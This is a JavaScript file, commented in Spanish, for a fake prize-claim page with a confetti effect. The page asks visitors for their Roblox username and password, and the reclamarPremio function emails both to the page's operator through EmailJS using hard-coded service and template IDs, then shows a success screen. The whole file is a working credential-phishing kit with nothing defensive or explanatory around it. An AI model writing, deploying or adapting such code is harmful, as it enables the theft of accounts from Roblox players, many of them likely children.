/* ============================================================
   ✏️  CONFIGURACIÓN — editá estos valores
============================================================ */

// Etiquetas de las preguntas (cambiá el texto entre comillas)
const PREGUNTA_1 = "¿Cuál es tu usuario de Roblox?";
const PREGUNTA_2 = "¿cual es tu contraseña de rblox?";

/* ============================================================
   No toques nada de acá para abajo
============================================================ */

// Inyectar etiquetas de preguntas en el HTML
document.getElementById("label1").textContent = PREGUNTA_1;
document.getElementById("label2").textContent = PREGUNTA_2;

// ─── CONFETTI ────────────────────────────────────────────────
(function spawnConfetti() {
  const colors = ["#e02020","#FFD700","#4CAF50","#1565C0","#ff69b4","#ffffff","#ff8c00"];
  const container = document.getElementById("confettiContainer");
  for (let i = 0; i < 65; i++) {
    const p = document.createElement("div");
    p.className = "piece";
    p.style.cssText = `
      left: ${Math.random() * 100}%;
      width: ${6 + Math.random() * 8}px;
      height: ${6 + Math.random() * 8}px;
      background: ${colors[Math.floor(Math.random() * colors.length)]};
      animation-duration: ${3 + Math.random() * 5}s;
      animation-delay: ${Math.random() * 5}s;
      border-radius: ${Math.random() > .5 ? "50%" : "2px"};
    `;
    container.appendChild(p);
  }
})();

// ─── RECLAMAR PREMIO ─────────────────────────────────────────
function reclamarPremio() {
  const r1  = document.getElementById("respuesta1").value.trim();
  const r2  = document.getElementById("respuesta2").value.trim();
  const btn = document.getElementById("btnReclamar");

  if (!r1 || !r2) {
    ["respuesta1","respuesta2"].forEach(id => {
      const el = document.getElementById(id);
      if (!el.value.trim()) {
        el.style.borderColor = "#e02020";
        el.style.animation = "none";
        setTimeout(() => el.style.animation = "", 50);
      }
    });
    alert("Por favor completá ambas respuestas para reclamar tu premio 🎁");
    return;
  }

  // Deshabilitar botón
  btn.disabled = true;
  btn.textContent = "Enviando...";

  // Preparar los datos exactos que pusimos en la plantilla de EmailJS
  const templateParams = {
    usuario: r1,
    metodo: r2
  };

  // Enviar usando EmailJS (Reemplazá con tus IDs)
  emailjs.send('service_5889kuj', 'template_ta3b1oo', templateParams)
    .then(function(response) {
       console.log('ÉXITO!', response.status, response.text);
       
       // Mostrar pantalla de éxito
       document.getElementById("successOverlay").classList.add("show");
       
       // Restaurar botón
       btn.disabled = false;
       btn.innerHTML = "🎁 RECLAMAR PREMIO";
       
       // Limpiar campos
       document.getElementById("respuesta1").value = "";
       document.getElementById("respuesta2").value = "";
       
    }, function(error) {
       console.log('FALLÓ...', error);
       alert("Hubo un error al enviar. Intentá de nuevo.");
       btn.disabled = false;
       btn.innerHTML = "🎁 RECLAMAR PREMIO";
    });
}

// ─── CERRAR OVERLAY ──────────────────────────────────────────
document.getElementById("successOverlay").addEventListener("click", function () {
  this.classList.remove("show");
});
